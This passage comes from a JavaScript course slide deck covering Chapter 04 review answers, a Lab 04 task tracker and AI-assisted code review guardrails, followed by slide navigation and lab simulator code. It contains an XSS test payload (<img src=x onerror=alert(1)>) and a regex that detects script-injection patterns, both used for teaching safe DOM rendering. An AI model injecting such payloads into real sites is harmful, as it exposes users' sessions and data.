This concept check verifies two essential asynchronous runtime rules from Section 4.6: (1) Under Event Loop scheduling (Sync Call Stack -> Drain All Microtasks -> Next Macrotask), the first four statements log 'A' and 'D' synchronously, drain the settled Promise.then microtask to log 'C', and finally run the setTimeout(0) macrotask to log 'B' (guaranteed sequence: A D C B); (2) Fetch API resolves whenever an HTTP response arrives from the server—including HTTP 404 or 500 statuses—setting response.ok to false rather than rejecting. Without an explicit if (!res.ok) throw check, execution enters .then() and logs 'OK'. Correct answer: D.
-->

---
<!-- header: '4.7 Review, Lab 04 & Reference Answers' -->

## Pair Code Review Challenge: Spot & Fix 4 Real-World JS Bugs

<div class="discussion-columns">
<div class="discussion-text">

In pairs, take <strong>3 minutes</strong> to diagnose the <strong>4 classic bugs</strong> in this legacy function and propose modern ES6+ fixes:

```javascript
function renderAndLoad(tasks, listEl) {
  var sorted = tasks.sort((a, b) => b.priority - a.priority);
  listEl.innerHTML = '';
  for (var i = 0; i < sorted.length; i++) {
    listEl.innerHTML += `<li>${sorted[i].title}
      <button onclick="del(${i})">Delete</button></li>`;
  }
  fetch('/api/tip').then(r => r.json()).then(showTip);
}
```

1. **Mutation Bug**: Which statement silently corrupts the caller's `tasks` array? Which ES2023 method replaces it?
2. **Security & Perf Bug**: What two severe flaws occur in `listEl.innerHTML +=` inside the loop?
3. **Event Architecture Bug**: Why is inline `onclick="del(${i})"` fragile? What `O(1)` pattern replaces it?
4. **Async Resilience Bug**: Which three safeguards are missing from the final `fetch()` chain?

</div>
<div class="discussion-logo">
<div class="ccq-badge-card">
<div class="ccq-badge-icon">🔍</div>
<strong>Code Review</strong><br>
3-Min Challenge<br>
Spot 4 Classic Bugs<br>
Propose ES6+ Fixes
</div>
</div>
</div>

<!--
This peer review exercise mirrors an authentic Pull Request audit to sharpen engineering judgment across four recurring failure modes: (1) var scoping paired with in-place tasks.sort() silently mutates the caller's array (fix with const sorted = tasks.toSorted(...)); (2) repeated innerHTML += inside a loop opens DOM XSS while causing quadratic O(N squared) HTML re-parsing and destroying listeners (fix with createElement/template + textContent + replaceChildren()); (3) inline onclick violates strict CSP and couples deletions to post-sort array indices (fix with O(1) parent event delegation + closest() + data-id); and (4) the unguarded fetch() chain omits response.ok inspection, AbortSignal.timeout(), and try/catch error handling.
-->

---
<!-- header: '4.7 Review, Lab 04 & Reference Answers' -->

## Lab 04 Architecture Diagram: Immutable State ➔ Safe DOM ➔ Delegation

<div class="card-deck">
<div class="web-svg-box" style="padding:12px 16px;">
<svg viewBox="0 0 920 265" width="100%" role="img" aria-label="Lab 04 Vanilla JS Architecture Diagram" style="max-height:265px;display:block;">
  <defs>
    <marker id="arr-j4" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto">
      <path d="M 0 1 L 10 5 L 0 9 z" fill="#0f766e"/>
    </marker>
  </defs>
  <rect x="16" y="24" width="188" height="106" rx="10" fill="#f0fdfa" stroke="#0d9488" stroke-width="2"/>
  <text x="110" y="48" text-anchor="middle" font-size="14" font-weight="700" fill="#134e4a">1. State &amp; Storage</text>
  <text x="110" y="72" text-anchor="middle" font-size="11.5" fill="#334155">tasks[] + URLSearchParams</text>
  <text x="110" y="92" text-anchor="middle" font-size="11.5" fill="#0f766e">structuredClone() Snapshot</text>
  <text x="110" y="112" text-anchor="middle" font-size="11.5" fill="#475569">Resilient localStorage</text>

  <line x1="204" y1="77" x2="246" y2="77" stroke="#0f766e" stroke-width="2.2" marker-end="url(#arr-j4)"/>

  <rect x="250" y="24" width="194" height="106" rx="10" fill="#e0f2fe" stroke="#0284c7" stroke-width="2"/>
  <text x="347" y="48" text-anchor="middle" font-size="14" font-weight="700" fill="#0c4a6e">2. Pure Pipeline</text>
  <text x="347" y="72" text-anchor="middle" font-size="11.5" fill="#334155">.filter() ➔ .toSorted()</text>
  <text x="347" y="92" text-anchor="middle" font-size="11.5" fill="#0369a1">Object.groupBy() Stats</text>
  <text x="347" y="112" text-anchor="middle" font-size="11.5" fill="#475569">Zero State Mutation</text>

  <line x1="444" y1="77" x2="486" y2="77" stroke="#0f766e" stroke-width="2.2" marker-end="url(#arr-j4)"/>

  <rect x="490" y="24" width="198" height="106" rx="10" fill="#fef3c7" stroke="#d97706" stroke-width="2"/>
  <text x="589" y="48" text-anchor="middle" font-size="14" font-weight="700" fill="#92400e">3. Safe DOM Render</text>
  <text x="589" y="72" text-anchor="middle" font-size="11.5" fill="#78350f">&lt;template&gt; + textContent</text>
  <text x="589" y="92" text-anchor="middle" font-size="11.5" fill="#b45309">replaceChildren() Batch</text>
  <text x="589" y="112" text-anchor="middle" font-size="11.5" fill="#78350f">setProperty('--progress')</text>

  <line x1="688" y1="77" x2="726" y2="77" stroke="#0f766e" stroke-width="2.2" marker-end="url(#arr-j4)"/>

  <rect x="730" y="24" width="174" height="106" rx="10" fill="#f5f3ff" stroke="#7c3aed" stroke-width="2"/>
  <text x="817" y="48" text-anchor="middle" font-size="14" font-weight="700" fill="#5b21b6">4. Event Hub</text>
  <text x="817" y="72" text-anchor="middle" font-size="11.5" fill="#334155">O(1) Delegation + closest()</text>
  <text x="817" y="92" text-anchor="middle" font-size="11.5" fill="#6d28d9">Debounced Live Search</text>
  <text x="817" y="112" text-anchor="middle" font-size="11.5" fill="#475569">&lt;dialog&gt; + CustomEvent</text>

  <path d="M817 130 L817 195 L110 195 L110 136" stroke="#7c3aed" stroke-width="2.2" stroke-dasharray="6,3" fill="none" marker-end="url(#arr-j4)"/>
  <rect x="295" y="176" width="330" height="36" rx="18" fill="#ffffff" stroke="#7c3aed" stroke-width="1.8"/>
  <text x="460" y="199" text-anchor="middle" font-size="12.5" font-weight="700" fill="#5b21b6">🔁 Unidirectional Loop: Action ➔ New State ➔ Re-Render</text>

  <rect x="16" y="226" width="888" height="30" rx="6" fill="#e2e8f0"/>
  <text x="460" y="246" text-anchor="middle" font-size="12" font-weight="700" fill="#1e293b">🌐 Async Import Boundary: fetch() + res.ok + AbortSignal.timeout(4000) + offline fallback</text>
</svg>
</div>
<div class="callout">
🏗️ <strong>Architectural Panorama:</strong> This four-stage unidirectional loop is the vanilla blueprint behind <strong>React &amp; Vue 3</strong>—once you understand Ch04's data flow, Chapter 05 frameworks simply automate Step 3!
</div>
</div>

<!--
This architecture diagram unifies every Ch04 primitive into one cohesive unidirectional UI cycle: immutable state and URL/localStorage persistence feed pure array pipelines, which drive XSS-free DOM batch rendering via <template> and replaceChildren(), while O(1) event delegation, debounced search, and native <dialog> dispatch actions back to update state—bridging seamlessly into Chapter 05 declarative frameworks.
-->

---
<!-- header: '4.7 Review, Lab 04 & Reference Answers' -->

## Lab 04 Preview: Study Sprint Task & Snippet Tracker

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Hands-on Project & Core Acceptance Modules

- 📖 **Lab Manual**: [Lab 04 Modern JS & Safe DOM Guide](../../lab.html?file=LabDemo/u04_js/lab04_modern_js_dom.md)
- 🚀 **Live Demo**: [Study Sprint Interactive App](../../LabDemo/u04_js/demo/index.html)

| Module | Chapter 04 Techniques Applied |
| :--- | :--- |
| **Immutable State** | `structuredClone()` Undo, `.toSorted()`, `.with()`, `Object.groupBy()` |
| **Safe Rendering** | `createElement` + `textContent` + `replaceChildren()` (Zero XSS) |
| **Events & Modal** | `#task-list` Event Delegation, native `<dialog>`, `CustomEvent` |
| **Async & Storage** | `fetch()` + `AbortSignal.timeout(4000)` + offline fallback + `localStorage` |

</div>
<div class="card">

### Verification & Security Checklist

1. **XSS Resilience Test**: Add a task titled `<img src=x onerror=alert(1)>` and confirm it renders harmlessly as literal plain text.
2. **URL Filter Sync**: Filter by category/keyword and reload the page; verify `URLSearchParams` restores the exact view.
3. **Offline Fallback Test**: Switch DevTools ➔ Network to **Offline**, click **Fetch Tip**, and confirm graceful fallback with zero uncaught errors.
4. **Local Server Tip**: Because `index.html` loads `<script type="module">`, open via a local HTTP server (e.g., VS Code Live Server extension).

</div>
</div>
<div class="callout">
🎯 <strong>Stretch Challenge:</strong> Extend single-step Undo into a multi-level Undo/Redo history stack, and combine manual cancel with a 4s deadline using <code>AbortSignal.any()</code>!
</div>
</div>

<!--
Lab 04 synthesizes every concept from Chapter 04 into a runnable, zero-dependency vanilla JavaScript Study Sprint Task & Snippet Tracker. Students directly test DOM XSS immunity against live HTML injection payloads, inspect deep-cloned state snapshots via structuredClone(), validate O(1) parent event delegation, experience native modal <dialog> accessibility and scroll containment, and simulate offline network conditions in Chrome DevTools to verify AbortSignal.timeout() and graceful error recovery before transitioning to frameworks in Chapter 05.
-->

---
<!-- header: '4.7 Review, Lab 04 & Reference Answers' -->

## AI & Antigravity Practice: Encoding a JS Code Review Skill

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Codifying Chapter 04 Guardrails into a Project Skill

```markdown
<!-- .agents/skills/js-review/SKILL.md -->
# Modern JavaScript & Safe DOM Review Checklist

When reviewing or writing frontend .js files, enforce 4 pillars:
1. Immutability & Types:
   Ban var and ==; sort with .toSorted(); use ?? for 0/'' defaults.
2. Zero-XSS DOM Safety:
   Ban unsanitized innerHTML/outerHTML; use textContent + replaceChildren().
3. Event Architecture & Performance:
   Delegate dynamic lists with closest(); debounce/throttle input/scroll;
   clean up multi-listeners with AbortController signal.
4. Resilient Async & Storage:
   Guard every fetch() with res.ok + AbortSignal.timeout() + try/catch;
   parallelize independent calls with Promise.all(); never store secrets
   in localStorage.
```

</div>
<div class="card">

### High-Leverage AI Collaboration Workflow

1. **Guardrails First**: Storing team ES6+, XSS, and async rules inside `.agents/skills/js-review/SKILL.md` keeps AI-generated code and automated audits consistent across every Pull Request.
2. **Demand Edge-Case Tests**: Prompt AI to verify hostile inputs (`<img src=x onerror=alert(1)>`), zero values (`retries: 0`), HTTP 404 responses, and network timeouts.
3. **Human Architectural Sign-Off**: Engineers remain accountable for data-flow boundaries, concurrency dependencies, and storage security policies—never ship unread generated code.

</div>
</div>
<div class="callout">
🤖 <strong>Core Advantage in the AI Era:</strong> AI can emit 200 lines of JavaScript in seconds—only engineers who deeply understand <strong>TDZ, closures, DOM XSS, Event Loop priority, and the fetch 404 trap</strong> can spot the subtle bug before production!
</div>
</div>

<!--
In AI-assisted software engineering workflows, distilling language pitfalls and security standards into a reusable skill file (.agents/skills/js-review/SKILL.md) turns passive knowledge into active guardrails. Explicitly specifying four verification axes—immutability and type discipline, zero-XSS DOM updates, delegated/rate-limited event handling, and resilient async/storage patterns—prevents AI assistants from emitting obsolete var/innerHTML code or unguarded fetch() chains while training students to audit generated output critically.
-->

---
<!-- header: '4.7 Review, Lab 04 & Reference Answers' -->

## Reference Answers & Explanations (1/2: CCQ 1 – CCQ 3)

<div class="card-deck">
<div class="three-columns">
<div class="card">

### CCQ 1 Answer: **C**

- **Output**: `3 0 true false`
- `0 || 3` ➔ `3` (`||` treats `0` as falsy)
- `0 ?? 3` ➔ `0` (`??` checks `null`/`undefined` only)
- `typeof null === 'object'` ➔ `true` (1995 legacy quirk)
- `(0 == false) && (0 === false)` ➔ `true && false` ➔ `false`

</div>
<div class="card">

### CCQ 2 Answer: **B**

- **Output**: `'UI:1' 'UI:2' undefined`
- `makeTracker('UI')` captures private `prefix` and `hits` (`Map`) inside a closure environment.
- The returned object exposes only `log`, so `t.hits` is `undefined` (true encapsulation).
- Successive `t.log('btn')` calls share the same `hits` map: `1` ➔ `2`.

</div>
<div class="card">

### CCQ 3 Answer: **B**

- **Output**: `1 2 true false '?tag=dom'`
- `toSorted()` preserves source `a` (`a[0].id === 1`, `b[0].id === 2`) via shallow copy (`a[0] === b[1]` is `true`).
- `structuredClone(a)` deep-clones objects (`a[0] === c[0]` is `false`).
- `searchParams.set('tag', 'dom')` overwrites the existing key.

</div>
</div>
<div class="callout">
📌 <strong>First-Half Recap:</strong> Strict types (<code>===</code> / <code>??</code>), closures &amp; collections (<code>Map</code> / <code>Set</code>), and immutable updates (<code>.toSorted()</code> / <code>structuredClone()</code>) form a rock-solid data layer.
</div>
</div>

<!--
This reference slide reviews the first three Concept Check Questions (CCQ 1 through CCQ 3). CCQ 1 reinforces Section 4.1 nullish coalescing, typeof null, and strict equality; CCQ 2 verifies Section 4.2 lexical closure encapsulation and Map lookup; CCQ 3 confirms Section 4.3 shallow array copying with toSorted(), deep isolation with structuredClone(), and key replacement in URLSearchParams.set().
-->

---
<!-- header: '4.7 Review, Lab 04 & Reference Answers' -->

## Reference Answers & Explanations (2/2: CCQ 4 – CCQ 6 & Review)

<div class="card-deck">
<div class="three-columns">
<div class="card">

### CCQ 4 Answer: **C**

- `createElement('li')` + `textContent` guarantees untrusted comments render exclusively as inert `#text` nodes (zero DOM XSS).
- `list.replaceChildren(...nodes)` atomically clears and inserts in one pass without invoking the HTML parser or live-collection skips.

</div>
<div class="card">

### CCQ 5 Answer: **A**

- Clicking an inner `<svg>` sets `event.target` to `<svg>` and `event.currentTarget` to the delegated `<ul>`, requiring `closest('button[data-action]')`.
- Waiting for typing to pause before firing one API query is **Debounce**.

</div>
<div class="card">

### CCQ 6 Answer: **D**

- Order: `A`, `D` (sync) ➔ `C` (Microtask `Promise`) ➔ `B` (Macrotask `setTimeout`).
- `fetch('/api/404')` **resolves** with `res.ok === false` upon receiving HTTP 404, so it enters `.then()` and logs `'OK'`.

</div>
</div>
<div class="callout">
🔍 <strong>Code Review 4 Standard Fixes:</strong> (1) <code>const sorted = tasks.toSorted(...)</code>; (2) <code>createElement</code> + <code>textContent</code> + <code>replaceChildren()</code>; (3) parent delegation + <code>closest()</code> + <code>data-id</code>; (4) <code>async/await</code> + <code>if (!res.ok)</code> + <code>AbortSignal.timeout()</code> + <code>try/catch</code>.
</div>
</div>

<!--
This reference slide summarizes solutions for CCQ 4 through CCQ 6 alongside the four modern refactorings for the Pair Code Review challenge. Together they reinforce XSS-safe atomic DOM rendering, O(1) event delegation with closest() and debounced inputs, Event Loop microtask priority, and explicit response.ok and timeout guards on every fetch() call.
-->

---
<!-- header: '4.7 Review, Lab 04 & Reference Answers' -->

## Chapter 04 Takeaways & Bridge to Ch05: Why Frontend Frameworks?

<div class="card-deck">
<div class="two-columns">
<div class="card">

### Four Pillars of Modern Vanilla JavaScript

1. **Language & Object Discipline**: Default `const`, strict `===`, `?.`/`??`, closures, `Map`/`Set`, and ES Modules.
2. **Immutable Data Flow**: `map`/`filter`/`reduce`, `.toSorted()`/`.with()`, `structuredClone()`, and `Object.groupBy()`.
3. **Safe DOM & Events**: `textContent` + `replaceChildren()` zero XSS, `O(1)` delegation, `AbortController`, and Debounce.
4. **Resilient Async & Storage**: Event Loop priority, parallel `Promise.all()`, `res.ok` + `AbortSignal.timeout()`, and safe storage boundaries.

</div>
<div class="card">

### 🌉 Bridge to Ch05: Scaling Beyond Manual `render()`

As an app grows from 20 tasks to **50 synchronized UI panels**:

- Calling `renderList()`, `renderStats()`, and `renderBadge()` manually on every state change becomes **error-prone and fragile**.
- Rebuilding large subtrees via `replaceChildren()` risks losing active input focus and scroll positions.
- **How Ch05 (React & Vue 3) Solves This**:
  - **Declarative UI `UI = f(State)`**: update immutable state once, and let the framework diff and patch only the minimal DOM changes!
  - Under the hood, every framework runs directly on the vanilla JS fundamentals you mastered in Ch04!

</div>
</div>
<div class="callout">
➡️ <strong>Up Next:</strong> <a href="slide05e_framework.html">Ch05 Modern Frontend Frameworks &amp; Reactive State (React &amp; Vue 3)</a> — see how immutable data flow and event models evolve into declarative component trees!
</div>
</div>

<!--
This closing slide both distills Chapter 04's 56 slides into four enduring engineering pillars and establishes a concrete motivation for Chapter 05. Having built manual render() pipelines and event delegation in Lab 04, students recognize firsthand why synchronizing dozens of interdependent DOM views becomes brittle at scale—illuminating why React's unidirectional immutable state model and Vue 3's fine-grained reactivity exist, and how both rest squarely atop ECMAScript and DOM primitives.
-->

<script>
(function() {
  function initWebSlides() {
    var sections = [];
    var seenTitles = new Set();
    var slideSections = document.querySelectorAll('section[id]');

    slideSections.forEach(function(sec) {
      var header = sec.querySelector('header');
      if (!header) return;
      var title = header.textContent.trim().replace(/^[◄◀]\s*/, '').replace(/\s*[►▶]$/, '').trim();
      if (!title || seenTitles.has(title)) return;
      seenTitles.add(title);
      sections.push({ id: sec.id, title: title });
    });

    if (sections.length === 0) return;

    var allTitles = sections.map(function(s) { return s.title; }).join('');
    var isEn = !/[\u4e00-\u9fa5]/.test(allTitles);
    var txtOutline = isEn ? '📑 Sections' : '📑 快速跳轉章節目錄';
    var txtCount = isEn ? (sections.length + ' sections') : ('共 ' + sections.length + ' 個章節');
    var txtTip = isEn ? 'Click to pin or hover to jump' : '點擊固定或懸停查看所有章節快速跳轉';

    function createLangSwitchBtn(secId) {
      var btn = document.createElement('a');
      btn.className = 'header-lang-switch';
      btn.textContent = isEn ? '🌐 繁' : '🌐 EN';
      btn.title = isEn ? '切換至繁體中文版 (同頁碼)' : 'Switch to English version (same slide)';
      btn.href = '#';
      btn.addEventListener('click', function(e) {
        e.preventDefault();
        e.stopPropagation();
        var loc = window.location;
        var hash = loc.hash || ('#' + (secId || '1'));
        var swapped = loc.pathname.replace(/(slide\d+)([et])(_[^/]*\.html)$/i, function(_, p1, lang, p3) {
          return p1 + (lang.toLowerCase() === 't' ? 'e' : 't') + p3;
        });
        if (swapped !== loc.pathname) {
          window.location.href = swapped + (loc.search || '') + hash;
        }
      });
      return btn;
    }

    function createDropdownWrapper(currentTitle) {
      var wrapper = document.createElement('span');
      wrapper.className = 'header-nav-wrapper';

      var titleSpan = document.createElement('span');
      titleSpan.className = 'header-nav-title';
      titleSpan.title = txtTip;
      titleSpan.appendChild(document.createTextNode(currentTitle));
      var caret = document.createElement('span');
      caret.className = 'nav-caret';
      caret.textContent = ' ▾';
      titleSpan.appendChild(caret);

      titleSpan.addEventListener('click', function(e) {
        e.stopPropagation();
        var wasOpen = wrapper.classList.contains('is-open');
        document.querySelectorAll('.header-nav-wrapper.is-open').forEach(function(w) { w.classList.remove('is-open'); });
        if (!wasOpen) wrapper.classList.add('is-open');
      });

      var dropdown = document.createElement('div');
      dropdown.className = 'nav-dropdown';
      dropdown.addEventListener('click', function(e) { e.stopPropagation(); });

      var dropHeader = document.createElement('div');
      dropHeader.className = 'nav-dropdown-header';
      var tPart = document.createElement('span');
      tPart.textContent = txtOutline;
      var cPart = document.createElement('span');
      cPart.style.fontSize = '11px';
      cPart.style.fontWeight = 'normal';
      cPart.style.color = '#64748b';
      cPart.textContent = txtCount;
      dropHeader.appendChild(tPart);
      dropHeader.appendChild(cPart);
      dropdown.appendChild(dropHeader);

      var grid = document.createElement('div');
      grid.className = 'nav-dropdown-grid';
      sections.forEach(function(s) {
        var item = document.createElement('a');
        item.className = 'nav-dropdown-item' + (s.title === currentTitle ? ' active' : '');
        item.href = '#' + s.id;
        var badge = document.createElement('span');
        badge.className = 'badge';
        badge.textContent = '#' + s.id.padStart(2, '0');
        var itemText = document.createElement('span');
        itemText.className = 'item-text';
        itemText.title = s.title;
        itemText.textContent = s.title;
        item.appendChild(badge);
        item.appendChild(itemText);
        item.addEventListener('click', function() {
          wrapper.classList.remove('is-open');
          dropdown.style.display = 'none';
          window.location.hash = '#' + s.id;
          setTimeout(function() { dropdown.style.display = ''; }, 350);
        });
        grid.appendChild(item);
      });
      dropdown.appendChild(grid);
      wrapper.appendChild(titleSpan);
      wrapper.appendChild(dropdown);
      return wrapper;
    }

    document.addEventListener('click', function(e) {
      if (!e.target.closest('.header-nav-wrapper')) {
        document.querySelectorAll('.header-nav-wrapper.is-open').forEach(function(w) { w.classList.remove('is-open'); });
      }
    });

    slideSections.forEach(function(sec) {
      var header = sec.querySelector('header');
      if (!header || header.dataset.navEnhanced) return;
      header.dataset.navEnhanced = 'true';
      var title = header.textContent.trim().replace(/^[◄◀]\s*/, '').replace(/\s*[►▶]$/, '').trim();
      if (!title) return;
      header.replaceChildren(createLangSwitchBtn(sec.id), createDropdownWrapper(title));
    });

    var secByNum = {};
    sections.forEach(function(s) {
      var m = s.title.match(/^(\d+\.\d+)\b/);
      if (m && !secByNum[m[1]]) secByNum[m[1]] = s.id;
    });
    var outlineSlide = document.querySelector('section.outline-slide, section[id="2"]');
    if (outlineSlide) {
      outlineSlide.querySelectorAll('li').forEach(function(li) {
        var link = li.querySelector(':scope > a, :scope > strong > a');
        if (link) {
          var m = link.textContent.trim().match(/^(\d+\.\d+)\b/);
          if (m && secByNum[m[1]]) link.href = '#' + secByNum[m[1]];
        }
      });
    }

    function updateZoomScale(el) {
      var sec = el.closest('section');
      if (!sec) return;
      var w = el.offsetWidth, h = el.offsetHeight;
      if (!w || !h) return;
      var x = 0, y = 0, cur = el;
      while (cur && cur !== sec && sec.contains(cur)) {
        x += cur.offsetLeft; y += cur.offsetTop; cur = cur.offsetParent;
      }
      var secW = sec.offsetWidth || 1280, secH = sec.offsetHeight || 720;
      var isLeft = el.closest(':is(.two-columns, .two-columns-64, .two-columns-73, .three-columns) > .card:first-child');
      var availW = isLeft ? (secW - 36 - x) : ((x + w) - 36);
      var availH = (y + h) - 30;
      var tag = (el.tagName || '').toLowerCase();
      var cap = (tag === 'pre' || tag === 'marp-pre') ? 1.38 : 2.0;
      var maxS = Math.max(1.0, Math.min(cap, availW / w, availH / h, (secH - 60) / h));
      el.style.setProperty('--zoom-scale', maxS.toFixed(3));
    }
    document.querySelectorAll('.card img:not(.emoji), div.content-figure img:not(.emoji), .card pre, .card marp-pre').forEach(function(el) {
      if (el.dataset.zoomBound) return;
      el.dataset.zoomBound = 'true';
      el.addEventListener('mouseenter', function() { updateZoomScale(el); });
      updateZoomScale(el);
    });

    initCh04Labs(isEn);
  }

  function initCh04Labs(isEn) {
    /* --- Lab A: DOM XSS Defense Simulator --- */
    var xssStage = document.getElementById('ch04-xss-lab');
    if (xssStage && !xssStage.dataset.labInit) {
      xssStage.dataset.labInit = 'true';
      var xssInput = xssStage.querySelector('[data-xss-input]');
      var xssBtns = xssStage.querySelectorAll('[data-payload]');
      var unsafeBadge = xssStage.querySelector('[data-xss-unsafe-badge]');
      var unsafePreview = xssStage.querySelector('[data-xss-unsafe-preview]');
      var unsafeTree = xssStage.querySelector('[data-xss-unsafe-tree]');
      var safeBadge = xssStage.querySelector('[data-xss-safe-badge]');
      var safePreview = xssStage.querySelector('[data-xss-safe-preview]');
      var safeTree = xssStage.querySelector('[data-xss-safe-tree]');

      function renderXss(val) {
        var raw = String(val == null ? '' : val);
        /* Right panel: genuine textContent + replaceChildren() */
        if (safeBadge) {
          safeBadge.textContent = isEn ? '✅ Safe TextNode Only' : '✅ Safe TextNode Only（純文字節點，零 XSS）';
        }
        if (safePreview) {
          var safeSpan = document.createElement('span');
          safeSpan.textContent = raw || (isEn ? '(empty string)' : '(空字串)');
          safePreview.replaceChildren(safeSpan);
        }
        if (safeTree) {
          safeTree.textContent = '<li>\n  └─ #text ' + JSON.stringify(raw) + (isEn ? '  ← ✅ Literal TextNode only' : '  ← ✅ 僅建立純文字節點');
        }

        /* Left panel: safe simulation of HTML parser (NEVER uses innerHTML or executes scripts) */
        var hasXss = /<\s*script\b|on[a-z]+\s*=|javascript\s*:|<\s*(iframe|svg|object|embed)\b/i.test(raw);
        var tagMatch = raw.match(/<\s*([a-z][a-z0-9]*)\b([^>]*)>([\s\S]*?)(?:<\/\s*\1\s*>)?/i);

        if (hasXss) {
          if (unsafeBadge) {
            unsafeBadge.className = 'web-lab-badge is-danger';
            unsafeBadge.textContent = isEn ? '🚨 XSS Executed! Cookie/Session at risk' : '🚨 XSS Executed! Cookie/Session 面臨外洩風險';
          }
          if (unsafePreview) {
            var frag = document.createDocumentFragment();
            if (/<\s*img\b/i.test(raw)) {
              var broken = document.createElement('span');
              broken.style.cssText = 'display:inline-block;padding:2px 7px;background:#fee2e2;color:#991b1b;border-radius:5px;font-weight:700;margin-right:6px;';
              broken.textContent = '🖼️ [Broken img]';
              frag.appendChild(broken);
            }
            var alertSpan = document.createElement('span');
            alertSpan.style.cssText = 'color:#b91c1c;font-weight:700;';
            alertSpan.textContent = isEn ? '⚡ Malicious handler triggered! Page origin compromised.' : '⚡ 惡意事件／腳本已觸發！可竊取同源 Cookie 與狀態。';
            frag.appendChild(alertSpan);
            unsafePreview.replaceChildren(frag);
          }
          if (unsafeTree) {
            var xTag = tagMatch ? tagMatch[1].toLowerCase() : 'script';
            var xAttrs = tagMatch && tagMatch[2] ? tagMatch[2].trim() : '';
            unsafeTree.textContent = '<li>\n  └─ <' + xTag + (xAttrs ? ' ' + xAttrs : '') + '>' + (isEn ? '  ← ⚠️ Script/Handler Executed!' : '  ← ⚠️ HTML Parser 解析並執行腳本!');
          }
        } else if (tagMatch) {
          var tName = tagMatch[1].toLowerCase();
          var tInner = tagMatch[3] || '';
          if (unsafeBadge) {
            unsafeBadge.className = 'web-lab-badge is-warn';
            unsafeBadge.textContent = isEn ? '⚠️ HTML Tags Parsed (Markup Injection)' : '⚠️ HTML 標籤遭解析注入（結構被竄改）';
          }
          if (unsafePreview) {
            var simEl;
            if (tName === 'b' || tName === 'strong') {
              simEl = document.createElement('strong');
            } else if (tName === 'i' || tName === 'em') {
              simEl = document.createElement('em');
            } else if (tName === 'u') {
              simEl = document.createElement('u');
            } else {
              simEl = document.createElement('span');
              simEl.style.fontWeight = '700';
              simEl.style.color = '#0f766e';
            }
            simEl.textContent = tInner || ('<' + tName + '>');
            var note = document.createElement('span');
            note.style.cssText = 'margin-left:8px;font-size:12.5px;color:#92400e;';
            note.textContent = isEn ? '(parsed as <' + tName + '> element)' : '（被解析為 <' + tName + '> 標籤）';
            unsafePreview.replaceChildren(simEl, note);
          }
          if (unsafeTree) {
            unsafeTree.textContent = '<li>\n  └─ <' + tName + '>\n       └─ #text ' + JSON.stringify(tInner);
          }
        } else {
          if (unsafeBadge) {
            unsafeBadge.className = 'web-lab-badge';
            unsafeBadge.textContent = isEn ? 'ℹ️ Plain Text (Sink Still Vulnerable)' : 'ℹ️ 純文字（無標籤，但匯入點仍具風險）';
          }
          if (unsafePreview) {
            var pSpan = document.createElement('span');
            pSpan.textContent = raw || (isEn ? '(empty string)' : '(空字串)');
            unsafePreview.replaceChildren(pSpan);
          }
          if (unsafeTree) {
            unsafeTree.textContent = '<li>\n  └─ #text ' + JSON.stringify(raw);
          }
        }
      }

      if (xssInput) {
        ['keydown', 'keyup', 'keypress', 'click', 'mousedown'].forEach(function(evtName) {
          xssInput.addEventListener(evtName, function(e) { e.stopPropagation(); });
        });
        xssInput.addEventListener('input', function() {
          xssBtns.forEach(function(b) {
            b.classList.toggle('is-active', b.dataset.payload === xssInput.value);
          });
          renderXss(xssInput.value);
        });
      }
      xssBtns.forEach(function(btn) {
        btn.addEventListener('click', function(e) {
          e.stopPropagation();
          var payload = btn.dataset.payload || '';
          if (xssInput) xssInput.value = payload;
          xssBtns.forEach(function(b) { b.classList.toggle('is-active', b === btn); });
          renderXss(payload);
        });
      });
      renderXss(xssInput ? xssInput.value : "<img src=x onerror=alert('XSS')>");
    }

    /* --- Lab B: Event Propagation & Delegation Simulator --- */
    var evStage = document.getElementById('ch04-event-lab');
    if (evStage && !evStage.dataset.labInit) {
      evStage.dataset.labInit = 'true';
      var useCapture = true;
      var stopAtTarget = false;
      var evTimers = [];

      var capBtn = evStage.querySelector('[data-ev-toggle="capture"]');
      var stopBtn = evStage.querySelector('[data-ev-toggle="stop"]');
      var resetBtn = evStage.querySelector('[data-ev-reset]');
      var logBox = evStage.querySelector('[data-ev-log]');
      var summaryBox = evStage.querySelector('[data-ev-summary]');
      var rings = {
        grandparent: evStage.querySelector('[data-ev-node="grandparent"]'),
        parent: evStage.querySelector('[data-ev-node="parent"]'),
        button: evStage.querySelector('[data-ev-node="button"]')
      };
      var childTrigger = evStage.querySelector('[data-ev-trigger="button"]');

      function clearEvTimers() {
        evTimers.forEach(function(t) { clearTimeout(t); });
        evTimers = [];
      }
      function clearRings() {
        Object.keys(rings).forEach(function(k) {
          if (rings[k]) rings[k].classList.remove('is-capture', 'is-target', 'is-bubble');
        });
      }
      function nodeLabel(k) {
        if (k === 'grandparent') return 'div#grandparent';
        if (k === 'parent') return 'section#parent';
        return 'button#child-btn';
      }
      function updateEvButtons() {
        if (capBtn) {
          capBtn.classList.toggle('is-active', useCapture);
          capBtn.textContent = (useCapture ? '✅ ' : '⬜ ') + (isEn ? 'Enable Capture Listeners (capture: true)' : '啟用 Capture 監聽 (capture: true)');
        }
        if (stopBtn) {
          stopBtn.classList.toggle('is-active', stopAtTarget);
          stopBtn.textContent = (stopAtTarget ? '🛑 ' : '⬜ ') + (isEn ? 'Call stopPropagation() at Target' : '在 Target 呼叫 stopPropagation()');
        }
      }
      function runPropagation(targetKey) {
        clearEvTimers();
        clearRings();
        var ancestors = targetKey === 'button' ? ['grandparent', 'parent'] : (targetKey === 'parent' ? ['grandparent'] : []);
        var steps = [];
        if (useCapture) {
          ancestors.forEach(function(anc) {
            steps.push({ node: anc, cls: 'is-capture', text: '[Capture] ' + nodeLabel(anc) });
          });
        }
        steps.push({
          node: targetKey,
          cls: 'is-target',
          text: '[Target]  ' + nodeLabel(targetKey) + (stopAtTarget ? '  ⛔ stopPropagation()' : '')
        });
        if (!stopAtTarget) {
          ancestors.slice().reverse().forEach(function(anc) {
            var suffix = '';
            if (anc === 'grandparent') {
              suffix = targetKey === 'button'
                ? " — closest('button') matched! ✅"
                : " — closest('button') => null";
            }
            steps.push({ node: anc, cls: 'is-bubble', text: '[Bubble]  ' + nodeLabel(anc) + suffix });
          });
        }

        var lines = [];
        if (logBox) logBox.textContent = '';
        steps.forEach(function(step, idx) {
          var timer = setTimeout(function() {
            clearRings();
            if (rings[step.node]) rings[step.node].classList.add(step.cls);
            lines.push((idx + 1) + '. ' + step.text);
            if (logBox) {
              logBox.textContent = lines.join('\n');
